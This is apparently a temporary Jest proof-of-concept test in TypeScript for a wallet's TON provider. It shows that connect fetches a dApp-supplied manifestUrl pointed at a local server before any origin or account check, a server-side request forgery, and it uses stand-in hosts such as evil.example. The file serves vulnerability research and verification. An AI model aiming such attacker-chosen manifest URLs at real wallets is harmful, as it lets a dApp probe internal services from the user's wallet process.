/**
 * t48-v1 - ATTACKER proof: ProviderApiTon.connect fetches the dApp-supplied
 * manifestUrl before any origin/account check (SSRF from the wallet process).
 *
 * TEMPORARY test - removed from the tree after the run.
 */
import type { AddressInfo } from 'node:net';
import http from 'node:http';

jest.mock('@onekeyhq/shared/src/background/backgroundDecorators', () => ({
  backgroundClass: () => (ctor: unknown) => ctor,
  backgroundMethod: () => () => undefined,
  permissionRequired: () => () => undefined,
  providerApiMethod: () => () => undefined,
}));

jest.mock('../vaults/factory', () => ({
  vaultFactory: { getVault: jest.fn() },
}));

jest.mock('../vaults/impls/ton/sdkTon/utils', () => ({
  getAccountVersion: jest.fn(() => 'v4'),
  getWalletContractInstance: jest.fn(() => ({
    createStateInit: jest.fn(async () => ({
      stateInit: { toBoc: () => new Uint8Array([0x01, 0x02]) },
    })),
  })),
}));

import ProviderApiTon from './ProviderApiTon';

describe('t48-v1 ProviderApiTon.connect manifest fetch', () => {
  let server: http.Server;
  let port: number;
  const received: string[] = [];

  beforeAll(async () => {
    server = http.createServer((req, res) => {
      received.push(req.url ?? '');
      res.setHeader('content-type', 'application/json');
      res.end(JSON.stringify({ name: 'x', url: 'https://evil.example' }));
    });
    await new Promise<void>((resolve) => {
      server.listen(0, '127.0.0.1', () => resolve());
    });
    port = (server.address() as AddressInfo).port;
  });

  afterAll(async () => {
    await new Promise<void>((resolve) => {
      server.close(() => resolve());
    });
  });

  function createProvider() {
    const dAppGetConnectedAccountsInfo = jest.fn(async () => [
      {
        account: {
          id: 'hd-1--m/44/607/0/0/0',
          address: 'EQDummyAddress',
          pub: 'aabbccdd',
          addressDetail: { baseAddress: 'EQDummyAddress' },
        },
        accountInfo: { accountId: 'hd-1--m/44/607/0/0/0', networkId: 'ton--mainnet' },
      },
    ]);
    const openConnectionModal = jest.fn(async () => undefined);
    const backgroundApi = {
      serviceDApp: { dAppGetConnectedAccountsInfo, openConnectionModal },
    };
    const provider = new ProviderApiTon({ backgroundApi } as never);
    return { provider, dAppGetConnectedAccountsInfo, openConnectionModal };
  }

  function makeRequest(origin: string) {
    return {
      origin,
      scope: 'ton',
      data: {
        id: 1,
        jsonrpc: '2.0',
        method: 'connect',
        params: [
          {},
          { manifestUrl: `http://127.0.0.1:${port}/manifest.json` },
        ],
      },
    };
  }

  it('server receives the GET from the wallet process; failure is only the origin comparison', async () => {
    const { provider, dAppGetConnectedAccountsInfo, openConnectionModal } =
      createProvider();
    received.length = 0;

    // origin host (dapp.example) != manifest url host (evil.example)
    await expect(
      provider.connect(makeRequest('https://dapp.example') as never, [] as never),
    ).rejects.toMatchObject({ message: 'App manifest content error' });

    // SSRF: the local server was hit with the dApp-chosen path
    expect(received).toEqual(['/manifest.json']);
    // fetch happens before any account/origin-approval step
    expect(dAppGetConnectedAccountsInfo).not.toHaveBeenCalled();
    expect(openConnectionModal).not.toHaveBeenCalled();
  });

  it('control: with matching origin host the same URL is fetched and the account path is reached', async () => {
    const { provider, dAppGetConnectedAccountsInfo, openConnectionModal } =
      createProvider();
    received.length = 0;

    const res = await provider.connect(
      makeRequest('https://evil.example') as never,
      [] as never,
    );

    expect(received).toEqual(['/manifest.json']);
    // proves the previous rejection came from the origin comparison only
    expect(dAppGetConnectedAccountsInfo).toHaveBeenCalledTimes(1);
    expect(openConnectionModal).not.toHaveBeenCalled();
    expect(res).toMatchObject({ network: '-239', publicKey: 'aabbccdd' });
  });
});
